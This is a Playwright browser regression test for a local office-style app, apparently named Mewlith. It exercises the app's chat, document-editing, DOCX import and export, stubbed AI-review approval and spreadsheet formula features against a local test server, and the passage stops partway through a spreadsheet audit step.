// Browser regressions against the real local server and a stubbed native launcher.
// No provider keys or model requests. PYTHON selects the installed engine interpreter.
const { chromium } = require('playwright');
const assert = require('node:assert/strict');
const { spawn, spawnSync } = require('node:child_process');
const { mkdtempSync, readFileSync, writeFileSync, mkdirSync, rmSync, existsSync, copyFileSync } = require('node:fs');
const { tmpdir } = require('node:os');
const path = require('node:path');
const { randomBytes } = require('node:crypto');
const root = path.resolve(__dirname, '../../..');
const data = mkdtempSync(path.join(tmpdir(), 'mewlith-ui-'));
const output = path.resolve(process.env.UI_SHOTS || path.join(data, 'screenshots'));
mkdirSync(output, { recursive: true });
const token = randomBytes(32).toString('hex');
const base = 'http://127.0.0.1:8876';
const server = spawn(process.env.PYTHON || 'python', ['-m', 'mewlith', 'serve', '--no-browser', '--port', '8876'], {
  cwd: root,
  // This smoke test exercises many renderer previews in one minute. Use a
  // higher limit only in its isolated ephemeral server, never in production.
  env: { ...process.env, MEWLITH_DATA_DIR: data, MEWLITH_LAUNCH_TOKEN: token,
    MEWLITH_SANDBOX: 'local', MEWLITH_RATE_LIMIT: '10000' },
  stdio: ['ignore', 'pipe', 'pipe'],
});
let log = '';
server.stdout.on('data', d => { log += d; });
server.stderr.on('data', d => { log += d; });
const delay = ms => new Promise(r => setTimeout(r, ms));
let browser;
(async () => {
  for (let i = 0; i < 100; i++) {
    if (server.exitCode !== null) throw new Error(`UI server exited: ${log}`);
    if (await fetch(`${base}/api/health`).then(r => r.ok).catch(() => false)) break;
    if (i === 99) throw new Error(`UI server never started: ${log}`);
    await delay(100);
  }
  browser = await chromium.launch({ ...(process.env.CHROMIUM_PATH ? { executablePath: process.env.CHROMIUM_PATH } : {}), args: ['--no-sandbox'] });
  const page = await browser.newPage({ viewport: { width: 1440, height: 1000 }, colorScheme: 'dark', reducedMotion: 'reduce' });
  // MEW-01: confirm/prompt are in-page ui-kit dialogs now, not native.
  // Returns a promise resolving once the dialog(s) were clicked, so a
  // dismiss-then-accept sequence can await the dismissal first; otherwise
  // both helpers can race on the same first dialog.
  const mwDialogClick = (accept = true, count = 1) => {
    const promise = new Promise((resolve, reject) => {
    const started = Date.now();
    let handled = 0;
    const tick = async () => {
      try {
        const sel = accept
          ? '.mw-dialog__actions .mw-btn--primary, .mw-dialog__actions .mw-btn--danger'
          : '.mw-dialog__actions .mw-btn:not(.mw-btn--primary):not(.mw-btn--danger)';
        const btn = page.locator(sel).first();
        if (await btn.count()) {
          await btn.click({ timeout: 1000 });
          handled++;
          if (handled >= count) { resolve(); return; }
        }
      } catch { /* dialog not there yet */ }
      if (Date.now() - started < 10000) setTimeout(tick, 50);
      else reject(new Error('mw-dialog never appeared'));
    };
    setTimeout(tick, 10);
    });
    promise.catch(() => {}); // unawaited callers must not crash the run
    return promise;
  };
  const acceptMwDialog = (count = 1) => mwDialogClick(true, count);
  const dismissMwDialog = () => mwDialogClick(false);
  // Address each particular dialog instead of polling and clicking whichever
  // primary button happens to be visible. The action must still be confirmed.
  const submitFilePrompt = async (name, text) => {
    const dialog = page.getByRole('dialog', {name});
    await dialog.getByRole('textbox').fill(text);
    await dialog.getByRole('button', {name:'Save', exact:true}).click();
    await dialog.waitFor({state:'hidden'});
  };
  const confirmFileOperation = async name => {
    const dialog = page.getByRole('dialog', {name});
    await dialog.getByRole('button', {name:'OK', exact:true}).click();
    await dialog.waitFor({state:'hidden'});
  };
  // Phase 4.1: starter templates load from the server, so choosing one is
  // asynchronous. Wait for the Studio's completion signal instead of racing it.
  const openVisualSection = async id => {
    const section = page.locator('#' + id);
    await section.waitFor();
    if (!await section.evaluate(el => el.open)) {
      await section.locator('summary').click();
    }
    assert.equal(await section.evaluate(el => el.open), true, id + ' must open via its visible summary');
  };
  const chooseVisualTemplate = async id => {
    await openVisualSection('vsAdvDesign');
    const select = page.locator('#vsTemplate');
    await select.evaluate(el => { delete el.dataset.applied; });
    await select.selectOption(id);
    await page.waitForFunction(want => document.querySelector('#vsTemplate')?.dataset.applied === want, id);
  };
  const addVisualPage = async expected => {
    await openVisualSection('vsAdvPages');
    await page.locator('#vsPageAdd').click();
    await page.waitForFunction(n => document.querySelectorAll('#vsPageTabs [data-page-index]').length === n, expected);
  };
  const errors = [];
  page.on('pageerror', e => errors.push(e.message));
  await page.goto(`${base}/?launch=${token}`);
  await page.locator('.hero h2').waitFor();
  assert.match(await page.locator('.hero h2').innerText(), /A little idea/);
  assert.match(await page.locator('.hero p').innerText(), /don't pick the tools/);
  assert.equal(await page.locator('#modeSeg').count(), 0, 'chat and assistant share one composer');
  assert.equal(await page.locator('#composer').count(), 1);
  assert.match(await page.locator('#approvalChip').innerText(), /Ask first/);
  assert.equal(await page.locator('#modelPick').count(), 1);
  assert.equal(await page.locator('.chip').count(), 8);
  assert.equal(await page.locator('#msgs').evaluate(el => el.scrollTop), 0, 'home must start at its heading');
  await page.locator('#msgs').evaluate(el => { el.scrollTop = el.scrollHeight; });
  assert.equal(await page.locator('#jumpLatest').isVisible(), false, 'starting ideas must not offer a latest reply');
  await page.getByRole('button', { name: 'Create', exact: true }).click();
  assert.equal(await page.locator('.chip').count(), 3);
  await page.getByRole('button', { name: 'Make slides' }).click();
  assert.match(await page.locator('#composerInput').inputValue(), /6-slide presentation/);
  await page.locator('#composerInput').fill('Keep this draft while I check settings');
  await page.locator('.nav [data-page="settings"]').click();
  await page.locator('.set-nav').waitFor();
  assert.match(await page.locator('[data-set-panel="assistant"]').innerText(), /You write the request/);
  assert.equal(await page.locator('[data-set-panel="assistant"] a[href="#/tools"]').count(), 0, 'the assistant section must not list tools');
  await page.locator('.set-nav [data-set="offline"]').click();
  await page.waitForFunction(() => /Running|Installed|Not installed|Could not check/.test(document.querySelector('#offlineBody')?.innerText || ''));
  assert.equal(await page.locator('.ai-status').isVisible(), true);
  assert.equal(await page.locator('#offlineSw').isVisible(), true);
  await page.screenshot({ path: path.join(output, 'settings-offline.png') });
  await page.locator('.set-nav [data-set="look"]').click();
  await page.locator('#themeSeg').waitFor();
  await page.screenshot({ path: path.join(output, 'settings-appearance.png') });
  await page.locator('.set-nav [data-set="more"]').click();
  assert.equal(await page.locator('[data-set-panel="more"] a[href="#/tools"]').isVisible(), true);
  await page.locator('.set-nav [data-set="assistant"]').click();
  await page.locator('#newChat').click();
  await page.waitForFunction(() => document.querySelector('#composerInput')?.value === 'Keep this draft while I check settings');
  assert.equal(await page.locator('#composerInput').inputValue(), 'Keep this draft while I check settings');
  await page.locator('#commandLaunch').click();
  await page.keyboard.press('Shift+Tab');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'paletteInput', 'palette must contain focus');
  await page.keyboard.press('Control+n');
  assert.equal(await page.locator('#palette').isVisible(), true, 'background shortcuts must not navigate');
  await page.keyboard.press('Escape');
  assert.equal(await page.evaluate(() => document.activeElement.id), 'commandLaunch', 'closing returns focus');
  // A real conversation exercises modal cancellation and per-conversation drafts.
  const conv = await page.evaluate(async () => (await fetch('/api/conversations', {
    method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify({ mode: 'chat' }),
  })).json());
  await page.evaluate(id => { location.hash = `#/c/${id}`; }, conv.id);
  await page.locator('#titleBtn').waitFor();
  assert.equal(await page.locator('#composerInput').inputValue(), '');
  await page.locator('#composerInput').fill('A separate conversation draft');
  await page.locator('#titleBtn').click();
  // MEW-01: rename uses the in-page ui-kit prompt, not the legacy #modal.
  const modal = page.locator('.mw-dialog');
  await modal.locator('.mw-dialog__input').waitFor();
  await page.keyboard.press('Shift+Tab');
  assert.equal(await page.evaluate(() => document.activeElement.closest('.mw-dialog') !== null), true);
  await page.keyboard.press('Escape');
  await modal.waitFor({ state: 'detached' });
  await page.locator('#newChat').click();
  await page.waitForFunction(() => document.querySelector('#composerInput')?.value === 'Keep this draft while I check settings');
  assert.equal(await page.locator('#composerInput').inputValue(), 'Keep this draft while I check settings');
  await page.locator('#composerInput').fill('');
  await page.screenshot({ path: path.join(output, 'workspace-dark.png') });
  // Document Assistant v1: real Office publishing, editable draft roundtrip,
  // uploaded document inspection and a non-destructive DOCX revision.
  await page.locator('.nav [data-page="documents"]').click();
  await page.locator('#dsHello').waitFor();
  assert.equal(await page.locator('#dsHello').innerText(), 'All your files, one place');
  await page.locator('.ds-drop').waitFor();
  await page.getByRole('link', { name: 'Advanced editor' }).click();
  await page.locator('#daSource').waitFor();
  await page.waitForFunction(() =>
    document.querySelector('#daMode')?.textContent === 'Editable Markdown source');
  assert.equal(await page.locator('#daMode').innerText(), 'Editable Markdown source');
  await page.locator('#daName').fill('Document smoke report');
  await page.locator('#daSource').fill('# Document smoke report\n\n## Findings\n\nOriginal body wording for review.');
  assert.match(await page.locator('#daPaper h1').innerText(),/Document smoke report/);
  const savingDocument=page.waitForResponse(r=>r.url().includes('/api/documents/save')&&r.request().method()==='POST');
  await page.locator('#daSave').click();
  const savedDocument=await savingDocument;
  assert.equal(savedDocument.status(),200,await savedDocument.text());
  const savedDraft=(await savedDocument.json()).path;
  assert.ok(savedDraft.endsWith('.document.json'));
  await page.waitForFunction(path=>[...document.querySelectorAll('#daLibrary [data-da-open]')]
    .some(x=>x.dataset.daOpen===path),savedDraft);
  const exportingDocument=page.waitForResponse(r=>r.url().includes('/api/documents/export')&&r.request().method()==='POST');
  await page.locator('#daExportWord').click();
  const exportedDocument=await exportingDocument;
  assert.equal(exportedDocument.status(),200,await exportedDocument.text());
  const wordFile=(await exportedDocument.json()).path;
  assert.ok(wordFile.endsWith('.docx'));
  const wordDownload=await page.request.get(base+'/api/files/download?path='+encodeURIComponent(wordFile));
  assert.equal(wordDownload.status(),200);
  const wordBytes=await wordDownload.body();
  assert.equal(wordBytes.subarray(0,2).toString('ascii'),'PK');
  // Reopen the native Markdown draft to verify its source was not flattened.
  await page.locator('#daSource').fill('Temporary unsaved text');
  acceptMwDialog();
  await page.locator('#daLibrary [data-da-open="'+savedDraft+'"]').click();
  await page.waitForFunction(()=>document.querySelector('#daSource')?.value.includes('Original body wording for review.'));
  assert.equal(await page.locator('#daName').inputValue(),'Document smoke report');
  // v2: native heading outline, table operations, layout, undo/redo and
  // persisted layout settings in a brand-new backward-compatible draft.
  assert.equal(await page.locator('#daOutline [data-da-heading]').count(),2);
  await page.locator('#daHeadingLevel').selectOption('3');
  await page.locator('#daSource').evaluate(el=>{
    const start=el.value.indexOf('Findings');el.focus();
    el.setSelectionRange(start,start);
  });
  await page.locator('[data-da-insert="heading"]').click();
  assert.match(await page.locator('#daSource').inputValue(),/### Findings/);
  assert.equal(await page.locator('#daPaper h3').count(),1);
  await page.locator('#daSource').evaluate(el=>{
    el.focus();el.setSelectionRange(el.value.length,el.value.length);
  });
  await page.locator('[data-da-insert="table"]').click();
  assert.equal(await page.locator('#daPaper .da-table').count(),1);
  assert.equal(await page.locator('#daPaper .da-table th').count(),3);
  await page.locator('#daSource').evaluate(el=>{
    const cursor=el.value.indexOf('Value 1');el.focus();el.setSelectionRange(cursor,cursor);
  });
  await page.locator('[data-da-insert="table-row"]').click();
  assert.equal(await page.locator('#daPaper .da-table tr').count(),4);
  await page.locator('#daOrientation').selectOption('landscape');
  await page.locator('#daPageSize').selectOption('Letter');
  await page.locator('#daFont').selectOption('Georgia');
  await page.locator('#daMargins').fill('3.1');
  await page.locator('#daMargins').press('Tab');
  await page.locator('#daFontSize').fill('13');
  await page.locator('#daFontSize').press('Tab');
  await page.locator('#daPageNumbers').uncheck();
  assert.equal(await page.locator('#daPaper').getAttribute('data-orientation'),'landscape');
  await page.locator('#daUndo').click();
  assert.equal(await page.locator('#daPageNumbers').isChecked(),true);
  await page.locator('#daRedo').click();
  assert.equal(await page.locator('#daPageNumbers').isChecked(),false);
  const savingV2=page.waitForResponse(r=>r.url().includes('/api/documents/save')&&r.request().method()==='POST');
  await page.locator('#daSave').click();
  const v2Response=await savingV2;
  assert.equal(v2Response.status(),200,await v2Response.text());
  const savedV2=(await v2Response.json()).path;
  const reopenedV2=await page.request.get(base+'/api/documents/open?path='+encodeURIComponent(savedV2));
  assert.equal(reopenedV2.status(),200);
  const v2Data=await reopenedV2.json();
  assert.equal(v2Data.options.orientation,'landscape');
  assert.equal(v2Data.options.page_size,'Letter');
  assert.equal(v2Data.options.font,'Georgia');
  assert.equal(v2Data.options.font_size,13);
  assert.equal(v2Data.options.page_numbers,false);
  assert.match(v2Data.markdown,/\| Column A \| Column B \|/);
  await page.screenshot({path:path.join(output,'document-assistant-v2-editor.png')});
  // v4 professional publishing uses only human-entered source details and a
  // server-side real DOCX preflight, without altering imported originals.
  await page.locator('#daPublication summary').click();
  await page.locator('#daTemplate').selectOption('academic-report');
  acceptMwDialog();
  await page.locator('#daApplyTemplate').click();
  // MEW-01: mwConfirm is async (native confirm was synchronous), so wait
  // for the handler to apply the template before asserting.
  await page.waitForFunction(() => document.querySelector('#daSource')?.value.includes('## Methodology'));
  assert.match(await page.locator('#daSource').inputValue(),/## Methodology/);
  await page.locator('#daUndo').click();
  assert.match(await page.locator('#daSource').inputValue(),/\| Column A \| Column B \|/);
  await page.locator('#daRefStyle').selectOption('ieee');
  await page.locator('#daPubAuthor').fill('Example Author');
  await page.locator('#daPubAuthor').press('Tab');
  await page.locator('#daPubHeader').fill('Academic review');
  await page.locator('#daPubHeader').press('Tab');
  await page.locator('#daCover').check();
  await page.locator('#daRefId').fill('author2025');
  await page.locator('#daRefAuthors').fill('Author, A.');
  await page.locator('#daRefYear').fill('2025');
  await page.locator('#daRefTitle').fill('Verified source title');
  await page.locator('#daRefType').selectOption('book');
  await page.locator('#daRefPublisher').fill('User-supplied publisher');
  await page.locator('#daAddReference').click();
  assert.equal(await page.locator('#daReferenceList .da-ref-card').count(),1);
  await page.locator('#daSource').evaluate(el=>{
    el.focus();el.setSelectionRange(el.value.length,el.value.length);
  });
  await page.locator('[data-da-cite="author2025"]').click();
  assert.match(await page.locator('#daSource').inputValue(),/\[@author2025\]$/);
  const checkingWord=page.waitForResponse(r=>r.url().includes('/api/documents/preflight')&&r.request().method()==='POST');
  await page.locator('#daPreflight').click();
  const preflight=await checkingWord;
  assert.equal(preflight.status(),200,await preflight.text());
  assert.equal((await preflight.json()).reference_count,1);
  const savingV4=page.waitForResponse(r=>r.url().includes('/api/documents/save')&&r.request().method()==='POST');
  await page.locator('#daSave').click();
  const v4Saved=await savingV4;
  assert.equal(v4Saved.status(),200,await v4Saved.text());
  const v4File=(await v4Saved.json()).path;
  const v4Opened=await page.request.get(base+'/api/documents/open?path='+encodeURIComponent(v4File));
  assert.equal(v4Opened.status(),200);
  const v4Draft=await v4Opened.json();
  assert.equal(v4Draft.publication.reference_style,'ieee');
  assert.equal(v4Draft.publication.references[0].title,'Verified source title');
  assert.match(v4Draft.markdown,/\[@author2025\]/);
  await page.screenshot({path:path.join(output,'document-assistant-v4-publication.png')});
  // v7 final reliability: private opt-in recovery and real OOXML acceptance
  // are user-controlled, reversible and cannot overwrite imported sources.
  await page.locator('#daAcceptance summary').click();
  assert.equal(await page.locator('#daRecoveryAuto').isChecked(),false);
  const v7Source=await page.locator('#daSource').inputValue();
  const savingRecovery=page.waitForResponse(r=>r.url().includes('/api/documents/recovery/save')&&
    r.request().method()==='POST');
  await page.locator('#daRecoverySave').click();
  const recoveryResp=await savingRecovery;
  assert.equal(recoveryResp.status(),200,await recoveryResp.text());
  const checkpointId=(await recoveryResp.json()).id;
  assert.equal(checkpointId.length,24);
  await page.locator('[data-recovery-load="'+checkpointId+'"]').waitFor();
  const auditing=page.waitForResponse(r=>r.url().includes('/api/documents/quality/audit')&&
    r.request().method()==='POST');
  await page.locator('#daQualityRun').click();
  const auditResponse=await auditing;
  assert.equal(auditResponse.status(),200,await auditResponse.text());
  const auditResult=await auditResponse.json();
  assert.equal(auditResult.files_saved,false);
  assert.equal(auditResult.human_review_required,true);
  assert.equal(auditResult.structurally_exportable,true);
  assert.match(await page.locator('#daQualityResult').innerText(),/human review is still required/i);
  await page.locator('#daSource').fill('Temporary unsaved modifications.');
  const loadingRecovery=page.waitForResponse(r=>r.url().includes('/api/documents/recovery/load')&&
    r.request().method()==='GET');
  acceptMwDialog();
  await page.locator('[data-recovery-load="'+checkpointId+'"]').click();
  const restoredResponse=await loadingRecovery;
  assert.equal(restoredResponse.status(),200,await restoredResponse.text());
  await page.waitForFunction(expected=>
    document.querySelector('#daSource')?.value===expected,v7Source);
  assert.equal(await page.locator('#daSource').inputValue(),v7Source,
    'explicitly restored checkpoint must match saved Markdown');
  await page.locator('#daUndo').click();
  assert.equal(await page.locator('#daSource').inputValue(),'Temporary unsaved modifications.');
  await page.locator('#daRedo').click();
  assert.equal(await page.locator('#daSource').inputValue(),v7Source);
  await page.locator('#daRecoveryAuto').check();
  assert.match(await page.locator('#daRecoveryStatus').innerText(),/enabled for this editing session/);
  await page.locator('#daRecoveryAuto').uncheck();
  assert.match(await page.locator('#daRecoveryStatus').innerText(),/Automatic recovery is off/);
  const deletingRecovery=page.waitForResponse(r=>r.url().includes('/api/documents/recovery/')&&
    r.request().method()==='DELETE');
  acceptMwDialog();
  await page.locator('[data-recovery-delete="'+checkpointId+'"]').click();
  const deletion=await deletingRecovery;
  assert.equal(deletion.status(),200,await deletion.text());
  await page.locator('#daRecoveryList').getByText('No private recovery checkpoints saved yet.').waitFor();
  await page.screenshot({path:path.join(output,'document-assistant-v7-recovery-acceptance.png')});
  // Restoring intentionally marks the new editor state unsaved. Accept the
  // standard "leave unsaved changes" confirmation before importing the file.
  acceptMwDialog();
  await page.locator('#daImportFile').setInputFiles({
    name:'review-import.docx',
    mimeType:'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
    buffer:wordBytes
  });
  await page.waitForFunction(()=>document.querySelector('#daMode')?.textContent?.includes('Read-only Office'));
  assert.match(await page.locator('#daExtracted').innerText(),/Original body wording for review/);
  assert.equal(await page.locator('#daEditBody').isVisible(),false);
  assert.equal(await page.locator('#daReplace').isVisible(),true);
  // v5: real DOCX structure inspection and explicit create-only copy editing.
  await page.locator('#daRichParagraph option').first().waitFor({state:'attached'});
  assert.equal(await page.locator('#daRich').isVisible(),true);
  await page.locator('#daRich summary').click();
  await page.locator('#daRichAction').selectOption('set_style');
  await page.locator('#daRichParagraph').selectOption('2');
  await page.locator('#daRichStyle').selectOption('Heading 3');
  const editingCopy=page.waitForResponse(r=>r.url().includes('/api/documents/docx/revise')&&r.request().method()==='POST');
  acceptMwDialog();
  await page.locator('#daRichSave').click();
  const updatedWord=await editingCopy;
  assert.equal(updatedWord.status(),200,await updatedWord.text());
  const richCopyPath=(await updatedWord.json()).path;
  assert.ok(richCopyPath.endsWith('.docx'));
  const richCopyDownload=await page.request.get(base+'/api/files/download?path='+encodeURIComponent(richCopyPath));
  assert.equal(richCopyDownload.status(),200);
  assert.equal((await richCopyDownload.body()).subarray(0,2).toString('ascii'),'PK');
  assert.match(await page.locator('#daRichStatus').innerText(),/separate document copy/i);
  const importPath=await page.locator('#daLibrary [data-da-open]')
    .filter({hasText:'review-import.docx'}).first().getAttribute('data-da-open');
  const untouchedOriginal=await page.request.get(base+'/api/files/download?path='+
    encodeURIComponent(importPath));
  assert.equal(untouchedOriginal.status(),200);
  assert.ok((await untouchedOriginal.body()).equals(wordBytes),
    'the original imported Word content must remain byte-for-byte unchanged');
  await page.screenshot({path:path.join(output,'document-assistant-v5-word-copy.png')});
  // v6: real local evidence retrieval from a checksum-pinned imported Word
  // document without model access, invented references or source writes.
  await page.locator('#daResearch summary').click();
  await page.locator('#daResearchSources input[type="checkbox"]').first()
    .waitFor({state:'attached'});
  const selectedSources=await page.locator('#daResearchSources input[type="checkbox"]:checked').count();
  assert.ok(selectedSources>=1,'current imported Word file becomes a research source');
  await page.locator('#daResearchQuestion').fill('What is the original body wording for review?');
  const searchingEvidence=page.waitForResponse(r=>
    r.url().includes('/api/documents/research/query')&&r.request().method()==='POST');
  await page.locator('#daResearchRun').click();
  const evidenceResponse=await searchingEvidence;
  assert.equal(evidenceResponse.status(),200,await evidenceResponse.text());
  assert.equal((await evidenceResponse.json()).mode,'evidence');
  await page.locator('#daResearchEvidence blockquote').first().waitFor();
  assert.match(await page.locator('#daResearchEvidence').innerText(),/Original body wording for review/);
  assert.match(await page.locator('#daResearchNotes').inputValue(),/Research evidence notes/);
  assert.match(await page.locator('#daResearchNotes').inputValue(),/not verified facts or bibliographic citations/);
  await page.locator('#daResearchMode').selectOption('outline');
  const searchingOutline=page.waitForResponse(r=>
    r.url().includes('/api/documents/research/query')&&r.request().method()==='POST');
  await page.locator('#daResearchRun').click();
  const outlineResponse=await searchingOutline;
  assert.equal(outlineResponse.status(),200,await outlineResponse.text());
  assert.equal((await outlineResponse.json()).mode,'outline');
  assert.match(await page.locator('#daResearchNotes').inputValue(),/Suggested academic structure/);
  const researchOriginal=await page.request.get(base+'/api/files/download?path='+
    encodeURIComponent(importPath));
  assert.ok((await researchOriginal.body()).equals(wordBytes),
    'research review must not modify the imported Word file');
  await page.screenshot({path:path.join(output,'document-assistant-v6-offline-research.png')});
  await page.locator('#daFind').fill('Original body wording');
  await page.locator('#daReplaceWith').fill('Reviewed and approved wording');
  acceptMwDialog();
  const revision=page.waitForResponse(r=>r.url().includes('/api/documents/replace-copy')&&r.request().method()==='POST');
  await page.locator('#daReplaceCopy').click();
  const revisedDocument=await revision;
  assert.equal(revisedDocument.status(),200,await revisedDocument.text());
  const revisionPath=(await revisedDocument.json()).path;
  assert.notEqual(revisionPath,wordFile);
  assert.match(await page.locator('#daStatus').innerText(),/revised copy/i);
  await page.screenshot({path:path.join(output,'document-assistant-v1-workspace.png')});
  // v3: deterministic intercepted local-AI responses. Python tests exercise
  // the real model-provider contract; browser tests prove explicit approval,
  // read-only imported summaries and reversible edit suggestions.
  assert.equal(await page.locator('#daAIAction').inputValue(),'summary',
    'imported Office documents must never expose a rewrite action');
  assert.equal(await page.locator('#daAIAction option[value="rewrite"]').isDisabled(),true);
  const quote='Original body wording for review.';
  const originalExtract=await page.locator('#daExtracted').innerText();
  assert.ok(originalExtract.includes(quote));
  let modelRequests=0;
  await page.route('**/api/documents/ai/review',async route=>{
    modelRequests++;
    const request=route.request().postDataJSON();
    const summary=request.mode==='summary';
    const data=summary
      ?{mode:'summary',provider:'ollama-local',model:'ci-local-stub',requires_approval:true,
        applied:false,source:'verified-import',selection:{start:0,end:originalExtract.length},
        sha256:request.source_sha256,proposal:null,changed:false,
        evidence:[{claim:'The imported document contains a statement about review.',
          quote,offset:originalExtract.indexOf(quote)}],
        explanation:'Verbatim source excerpt verified.',limitations:'Verify AI interpretation.'}
      :{mode:'proofread',provider:'ollama-local',model:'ci-local-stub',requires_approval:true,
        applied:false,source:'editable',selection:{start:request.start,end:request.end},
        sha256:request.sha256,proposal:'This sentence has an error.',changed:true,
        evidence:[],explanation:'Corrected grammar.',limitations:'Review the suggested wording.'};
    await route.fulfill({status:200,contentType:'application/json',body:JSON.stringify(data)});
  });
  await page.locator('#daAIRun').click();
  await page.locator('#daAIResult .da-ai-evidence blockquote').waitFor();
  assert.equal(await page.locator('#daAIApply').isVisible(),false);
  assert.match(await page.locator('#daAIEvidence').innerText(),/Original body wording/);
  await page.locator('#daNew').click();
  await page.locator('#daSource').fill('This sentences has a error.\n\nThe source remains unchanged.');
  await page.locator('#daAIAction').selectOption('proofread');
  await page.locator('#daSource').evaluate(el=>{
    el.focus();el.setSelectionRange(0,'This sentences has a error.'.length);
  });
  const originalAIText=await page.locator('#daSource').inputValue();
  await page.locator('#daAIRun').click();
  await page.locator('#daAIProposal').waitFor({state:'visible'});
  assert.equal(await page.locator('#daAIProposal').inputValue(),'This sentence has an error.');
  assert.equal(await page.locator('#daSource').inputValue(),originalAIText,
    'review must not automatically change document content');
  assert.equal(await page.locator('#daAIApply').isVisible(),true);
  acceptMwDialog();
  await page.locator('#daAIApply').click();
  await page.waitForFunction(() => document.querySelector('#daSource')?.value.startsWith('This sentence has an error.'));
  assert.match(await page.locator('#daSource').inputValue(),/^This sentence has an error\./);
  assert.match(await page.locator('#daSource').inputValue(),/The source remains unchanged/);
  await page.locator('#daUndo').click();
  assert.equal(await page.locator('#daSource').inputValue(),originalAIText);
  await page.locator('#daRedo').click();
  assert.match(await page.locator('#daSource').inputValue(),/^This sentence has an error\./);
  assert.equal(modelRequests,2);
  // A stale review must be refused even when a model returns a valid proposal.
  await page.locator('#daAIClear').click();
  await page.locator('#daSource').evaluate(el=>{
    el.focus();el.setSelectionRange(0,'This sentence has an error.'.length);
  });
  await page.locator('#daAIRun').click();
  await page.locator('#daAIProposal').waitFor({state:'visible'});
  await page.locator('#daSource').fill('New text written while review was open.');
  await page.locator('#daAIApply').click();
  assert.equal(await page.locator('#daSource').inputValue(),
    'New text written while review was open.','stale AI proposal must not overwrite fresh edits');
  await page.screenshot({path:path.join(output,'document-assistant-v3-offline-ai-review.png')});
  await page.locator('#newChat').click();
  await page.locator('.hero h2').waitFor();
  // Spreadsheet v1: real browser -> authenticated Python API -> genuine XLSX.
  await page.locator('.nav [data-page="spreadsheets"]').click();
  await page.locator('#ssBookName').waitFor();
  await page.locator('#ssBookName').fill('QA offline workbook');
  await page.locator('#ssGrid input[data-row="1"][data-col="1"]').fill('42.50');
  // V3 browser acceptance: style B2, freeze panes, width and validated numeric column.
  await page.locator('#ssStyleBold').check();
  await page.locator('#ssStyleFill').fill('#dce8f2');
  await page.locator('#ssStyleFormat').selectOption('gbp');
  await page.locator('#ssApplyStyle').click();
  await page.locator('#ssToolsColumn').selectOption('1');
  await page.locator('#ssFreeze').selectOption('both');
  await page.locator('#ssWidth').fill('25');
  await page.locator('#ssApplyLayout').click();
  await page.locator('#ssValidationKind').selectOption('decimal');
  await page.locator('#ssValidationMin').fill('0');
  await page.locator('#ssValidationMax').fill('100');
  await page.locator('#ssApplyValidation').click();
  const bookSaving=page.waitForResponse(r=>r.url().includes('/api/spreadsheets/save')&&
    r.request().method()==='POST');
  await page.locator('#ssSave').click();
  const bookSaved=await bookSaving;
  assert.equal(bookSaved.status(),200,'private workbook save should succeed');
  const workbookPath=(await bookSaved.json()).path;
  assert.ok(workbookPath.endsWith('.sheet.json'));
  const storedV3=await page.request.get(base+'/api/spreadsheets/load?path='+encodeURIComponent(workbookPath));
  assert.equal(storedV3.status(),200);
  const styledSheet=(await storedV3.json()).workbook.sheets[0];
  assert.equal(styledSheet.cell_styles.B2.bold,true);
  assert.equal(styledSheet.cell_styles.B2.number_format,'gbp');
  assert.equal(styledSheet.freeze,'both');
  assert.equal(styledSheet.column_widths.B,25);
  assert.equal(styledSheet.validations[0].kind,'decimal');
  const bookExporting=page.waitForResponse(r=>r.url().includes('/api/spreadsheets/export')&&
    r.request().method()==='POST');
  await page.locator('#ssExport').click();
  const bookExported=await bookExporting;
  assert.equal(bookExported.status(),200);
  const workbookXlsx=(await bookExported.json()).path;
  assert.ok(workbookXlsx.endsWith('.xlsx'));
  assert.ok((await page.request.get(base+'/api/files/download?path='+encodeURIComponent(workbookXlsx))).ok());

  // V2: formula evaluation, dependency change and history are exercised via the real API.
  assert.equal(await page.locator('#ssCalcMode').inputValue(),'formulas');
  await page.locator('#ssGrid input[data-row="1"][data-col="2"]').fill('=B2*2');
  const calculating=page.waitForResponse(r=>r.url().includes('/api/spreadsheets/calculate')&&
    r.request().method()==='POST');
  await page.locator('#ssCalculate').click();
  assert.equal((await calculating).status(),200);
  await page.waitForFunction(() =>
    document.querySelector('#ssCalcResults')?.textContent?.includes('C2 = 85'));
  await page.locator('#ssUndo').click();
  assert.equal(await page.locator('#ssGrid input[data-row="1"][data-col="2"]').inputValue(),'');
  await page.locator('#ssRedo').click();
  assert.equal(await page.locator('#ssGrid input[data-row="1"][data-col="2"]').inputValue(),'=B2*2');
  await page.waitForFunction(() =>
    document.querySelector('#ssCalcResults')?.textContent?.includes('C2 = 85'));
  await page.locator('#ssGrid input[data-row="1"][data-col="1"]').fill('20');
  await page.locator('#ssCalculate').click();
  await page.waitForFunction(() =>
    document.querySelector('#ssCalcResults')?.textContent?.includes('C2 = 40'));
  await page.locator('#ssGrid input[data-row="2"][data-col="0"]').fill('=A3');
  await page.locator('#ssCalculate').click();
  await page.waitForFunction(() =>
    document.querySelector('#ssCalcResults')?.textContent?.includes('#CYCLE!'));
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v2-formulas.png')});
  await page.locator('#ssUndo').click();
  await page.waitForFunction(() =>
    !document.querySelector('#ssCalcResults')?.textContent?.includes('#CYCLE!'));
  await page.locator('#ssSortAsc').click();
  await page.waitForFunction(() =>
    document.querySelector('#ssStatus')?.textContent?.includes('Sorting worksheets with formulas'));
  await page.locator('#ssFilterText').fill('20');
  assert.equal(await page.locator('#ssGrid tbody tr:not([hidden])').count(),2,
    'filter shows header plus the matching B-column row');
  await page.locator('#ssClearFilter').click();
  assert.equal(await page.locator('#ssGrid tbody tr[hidden]').count(),0,
    'clearing filters restores every row');
  await page.screenshot({path:path.join(output,'invoice-spreadsheet-v3-professional-editing.png')});

  // V6 model-free quality audit must run without Ollama and never change cell state.
  const beforeAudit=await page.locator('#ssGrid input[data-row="1"][data-col="1"]').inputValue();
  const auditingV6=page.waitForResponse(r=>
    r.url().includes('/api/spreadsheets/ai/audit')&&r.request().method()==='POST');
  await page.locator('#saiAudit').click();
  const auditedV6=await auditingV6;
  assert.equal(auditedV6.status(),200);
  const qualityV6=await auditedV6.json();
  assert.equal(qualityV6.applied,false);
  assert.equal(typeof qualityV6.snapshot_sha256,'string');
  assert.equal(qualityV6.snapshot_sha256.length,64);
  assert.equal(await page.locator('#ssGrid input[data-row="1"][data-col="1"]').inputValue(),beforeAudit);
  await page.locator('#saiMode').selectOption('formula');
  await page.locator('#saiTarget').fill('D2');
